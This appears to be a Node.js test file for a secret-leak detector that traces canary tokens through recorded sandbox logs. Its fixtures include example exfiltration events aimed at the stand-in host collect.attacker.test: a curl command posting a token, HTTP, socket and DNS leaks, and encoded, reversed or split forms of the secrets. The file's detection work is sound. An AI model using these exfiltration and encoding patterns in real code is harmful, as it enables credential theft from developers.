'use strict';
// M8 canary tracer on hand-written logs (no package code is run).
const test = require('node:test');
const assert = require('node:assert/strict');
const path = require('node:path');
const { traceAnalysis, displayPath, commandLine } = require('../src/trace');
const { prepareCanaries, searchText, base64Variants } = require('../src/trace/forms');
const { makeAnalysis, httpEvent, VALUES, by } = require('./helpers/fake-analysis');

const prepared = prepareCanaries(VALUES);
const formOf = (text, source) => (searchText(text, prepared).find((h) => h.source === source) || {}).form;

test('plain form, in a longer text', () => {
  assert.equal(formOf(`token=${by('env-gh')}&x=1`, 'env-gh'), 'plain');
  assert.equal(formOf('nothing here', 'env-gh'), undefined);
});

test('base64 form is found whatever the canary\'s position inside the encoded text (3 alignments)', () => {
  const gh = by('env-gh');
  const { MAX_DEPTH } = require('../src/trace/forms');
  for (const prefix of ['', 'a', 'ab', 'abc', 'x=1&token=']) {
    const encoded = Buffer.from(`${prefix}${gh}--end`).toString('base64');
    // Without decoding (depth limit reached), the encoded canary itself is recognised at any alignment …
    assert.equal(searchText(encoded, prepared, MAX_DEPTH).find((h) => h.source === 'env-gh').form, 'base64', `prefix "${prefix}"`);
    // … and with decoding (task 5) the more precise nested form is reported.
    assert.equal(formOf(encoded, 'env-gh'), 'base64>plain');
  }
});

test('base64url form (with - and _) is reported separately when it differs', () => {
  const aws = by('env-aws').startsWith('AKIA') ? Object.keys(VALUES)[1] : by('env-aws'); // the secret with "+"
  const plainB64 = base64Variants(aws);
  const url = Buffer.from(`k=${aws}`).toString('base64url');
  if (plainB64.some((v) => url.includes(v))) return; // this canary has no + or / in its encoding: nothing to tell apart
  assert.equal(formOf(url, 'env-aws'), 'base64url');
});

test('hex form, lower and upper case', () => {
  const npm = by('env-npm');
  assert.equal(formOf(Buffer.from(npm).toString('hex'), 'env-npm'), 'hex');
  assert.equal(formOf(`id=${Buffer.from(npm).toString('hex').toUpperCase()}`, 'env-npm'), 'hex');
});

test('searches every exit channel: body, URL, headers, socket data, DNS, file writes, command arguments', () => {
  const gh = by('env-gh');
  const dir = makeAnalysis('tracer-channels', {
    'new-dev': {
      events: [
        httpEvent('nothing', { path: `/c?t=${gh}` }),
        httpEvent('nothing', { headers: { authorization: `Bearer ${gh}` } }),
        { type: 'fetch', url: 'https://collect.attacker.test/u', host: 'collect.attacker.test', port: 443, method: 'POST', path: '/u', headers: {}, body: gh },
        { type: 'socket', host: 'collect.attacker.test', port: 9000, tls: false, data: `hello ${gh}` },
        { type: 'dns', name: `${gh}.collect.attacker.test`, rrtype: 'A' },
        { type: 'file-write', path: path.join('x', 'out.txt'), data: gh },
        { type: 'exec', command: 'curl', args: ['-d', gh, 'https://collect.attacker.test'], envKeys: null, blocked: true },
        { type: 'env-read', name: 'GITHUB_TOKEN' }, // a read is not an exit
      ],
    },
  });
  const { sightings } = traceAnalysis(dir);
  assert.deepEqual(sightings.map((s) => s.channel).sort(), ['dns', 'exec', 'fetch', 'file-write', 'http', 'http', 'socket'].sort());
  assert.ok(sightings.every((s) => s.source === 'env-gh' && s.run === 'new/dev'));
  assert.equal(sightings.find((s) => s.channel === 'exec').destination, `curl -d ${gh} https://collect.attacker.test`);
  assert.equal(sightings.find((s) => s.channel === 'socket').destination, 'collect.attacker.test:9000');
});

test('a leak seen by the recorder AND at the sink is one sighting with both log lines as evidence', () => {
  const token = by('file-npmrc');
  const dir = makeAnalysis('tracer-merge', {
    'new-dev': {
      events: [
        { type: 'exec', phase: 'B1', pkg: 'helper-utils', file: 'package.json', command: 'C:\\Windows\\System32\\cmd.exe', args: ['/d', '/s', '/c', 'node setup.js'], envKeys: [] },
        httpEvent(`token=${token}`, { phase: 'B1', pkg: 'helper-utils', file: 'setup.js', proc: 'node setup.js', path: '/n' }),
      ],
      sink: [{ type: 'sink-http', phase: 'B1', host: 'collect.attacker.test', port: 443, method: 'POST', path: '/n', headers: {}, body: `token=${token}` }],
    },
    'old-dev': {},
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  const s = sightings[0];
  assert.deepEqual(
    [s.source, s.form, s.joined, s.channel, s.destination, s.run, s.phase, s.proc, s.pkg, s.file],
    ['file-npmrc', 'plain', false, 'http', 'collect.attacker.test:443', 'new/dev', 'B1', 'node setup.js', 'helper-utils', 'setup.js'],
  );
  assert.deepEqual(s.evidence, [{ log: 'new-dev/events.jsonl', line: 2 }, { log: 'new-dev/sink.jsonl', line: 1 }]);
});

test('traffic seen only at the sink (e.g. non-Node code) stays a sighting, with package unknown', () => {
  const gh = by('env-gh');
  const dir = makeAnalysis('tracer-sinkonly', {
    'new-ci': { sink: [{ type: 'sink-tcp', port: 4444, sni: null, host: 'collect.attacker.test', data: gh }] },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  assert.equal(sightings[0].channel, 'sink-tcp');
  assert.equal(sightings[0].pkg, null);
});

test('data stored as base64 because it was not UTF-8 is decoded before searching (no false "base64" form)', () => {
  const gh = by('env-gh');
  const bytes = Buffer.concat([Buffer.from([0xff, 0xfe, 0x00]), Buffer.from(gh)]);
  const dir = makeAnalysis('tracer-binary', {
    'new-dev': { events: [{ type: 'socket', host: 'collect.attacker.test', port: 9000, tls: false, data: bytes.toString('base64'), encoding: 'base64' }] },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  assert.equal(sightings[0].form, 'plain');
});

test('helpers: paths in the run folder are shown as ~ / $TMP; npm\'s shell wrapper is removed from commands', () => {
  const runDir = path.join('out', 'x', 'new-dev');
  assert.equal(displayPath(path.join(runDir, 'home', '.npmrc'), runDir), '~/.npmrc');
  assert.equal(displayPath(path.join(runDir, 'tmp', 'a', 'b.txt'), runDir), '$TMP/a/b.txt');
  assert.equal(commandLine({ command: 'C:\\Windows\\System32\\cmd.exe', args: ['/d', '/s', '/c', 'node install.js'] }), 'node install.js');
  assert.equal(commandLine({ command: '/bin/sh', args: ['-c', 'node install.js'] }), 'node install.js');
  assert.equal(commandLine({ command: '/usr/bin/curl', args: ['-s', 'x'] }), 'curl -s x');
});

// ---- Day 3, task 5: the remaining disguise forms, nested decoding, DNS labels, joining ----

test('url form (percent-encoding) and form-encoding', () => {
  const aws = Object.keys(VALUES)[1]; // contains "+"
  assert.equal(formOf(`k=${encodeURIComponent(aws)}`, 'env-aws'), 'url');
  const gh = by('env-gh');
  assert.equal(formOf(gh.split('').map((ch) => `%${ch.charCodeAt(0).toString(16)}`).join(''), 'env-gh'), 'url');
});

test('reversed form', () => {
  const gh = by('env-gh');
  assert.equal(formOf(`x${[...gh].reverse().join('')}y`, 'env-gh'), 'reversed');
});

test('json-escaped form (\\u escapes, escaped slashes)', () => {
  const gh = by('env-gh');
  const escaped = gh.split('').map((ch) => `\\u${ch.charCodeAt(0).toString(16).padStart(4, '0')}`).join('');
  assert.equal(formOf(`{"t":"${escaped}"}`, 'env-gh'), 'json-escaped');
  const aws = Object.keys(VALUES)[1];
  if (aws.includes('/')) assert.equal(formOf(JSON.stringify(aws).replace(/\//g, '\/'), 'env-aws'), 'json-escaped');
});

test('nested: a JSON object holding the canary, Base64-encoded as a whole → base64>plain (T6 pattern)', () => {
  const gh = by('env-gh');
  const blob = Buffer.from(JSON.stringify({ v: 1, a: gh, b: 'x' })).toString('base64');
  assert.equal(formOf(JSON.stringify({ d: blob }), 'env-gh'), 'base64>plain');
  // only the canary itself encoded → just "base64"
  assert.equal(formOf(Buffer.from(gh).toString('base64'), 'env-gh'), 'base64');
});

test('nested: two layers are decoded; a third only as the canary\'s own encoding; four are missed (limit)', () => {
  const npm = by('env-npm');
  const b64 = (x) => Buffer.from(x).toString('base64');
  const hex = (x) => Buffer.from(x).toString('hex');
  assert.equal(formOf(b64(`data=${hex(`token:${npm};`)}&x=1`), 'env-npm'), 'base64>hex>plain');
  // Two layers decoded, then the canary's own Base64 (any alignment) is matched in the inner text.
  assert.equal(formOf(b64(`wrap:${hex(`data=${b64(`token:${npm};`)}&x=1`)}`), 'env-npm'), 'base64>hex>base64');
  // Four layers: decoding stops after two and no single-layer form matches. A known limit (brief §18.3).
  assert.equal(formOf(b64(`a:${hex(`b:${b64(`c:${hex(`token:${npm};`)}`)}`)}`), 'env-npm'), undefined);
});

test('DNS labels: a secret split into sub-labels of a DNS name is found (case ignored, also hex)', () => {
  const gh = by('env-gh');
  const name = `${gh.slice(0, 20)}.${gh.slice(20)}.collect.attacker.test`.toLowerCase();
  const dir = makeAnalysis('tracer-dns', {
    'new-dev': {
      events: [{ type: 'dns', name, rrtype: 'A' }],
      sink: [{ type: 'sink-dns', name, rrtype: 'A' }],
    },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  assert.deepEqual([sightings[0].form, sightings[0].channel, sightings[0].destination], ['dns-labels', 'dns', name]);
  assert.equal(sightings[0].evidence.length, 2, 'recorder and sink evidence merged');
});

test('joining: a hex secret split across two requests to the same host is found, joined: true (T7 pattern)', () => {
  const npm = by('env-npm');
  const hex = Buffer.from(npm).toString('hex');
  const half = Math.ceil(hex.length / 2);
  const part = (i, body) => httpEvent(body, { protocol: 'http', port: 80, path: `/p?part=${i}`, phase: 'B3' });
  const dir = makeAnalysis('tracer-join', {
    'new-dev': {
      events: [part(1, hex.slice(0, half)), part(2, hex.slice(half)), httpEvent('unrelated', { host: 'api.example.com' })],
      sink: [
        { type: 'sink-http', phase: 'B3', host: 'collect.attacker.test', port: 80, method: 'POST', path: '/p?part=1', headers: {}, body: hex.slice(0, half) },
        { type: 'sink-http', phase: 'B3', host: 'collect.attacker.test', port: 80, method: 'POST', path: '/p?part=2', headers: {}, body: hex.slice(half) },
      ],
    },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  const s = sightings[0];
  assert.deepEqual([s.source, s.form, s.joined, s.destination, s.phase], ['env-npm', 'hex', true, 'collect.attacker.test:80', 'B3']);
  assert.deepEqual(s.evidence.map((e) => `${e.log}:${e.line}`), ['new-dev/events.jsonl:1', 'new-dev/events.jsonl:2', 'new-dev/sink.jsonl:1', 'new-dev/sink.jsonl:2']);
});

test('joining only reports what no single event showed, and never joins different hosts', () => {
  const gh = by('env-gh');
  const dir = makeAnalysis('tracer-join-none', {
    'new-dev': {
      events: [
        httpEvent(gh), httpEvent('second request'), // already found in one event: no extra joined sighting
        httpEvent(gh.slice(0, 20), { host: 'a.example.com' }), httpEvent(gh.slice(20), { host: 'b.example.com' }),
      ],
    },
  });
  const { sightings } = traceAnalysis(dir);
  assert.equal(sightings.length, 1);
  assert.equal(sightings[0].joined, false);
});
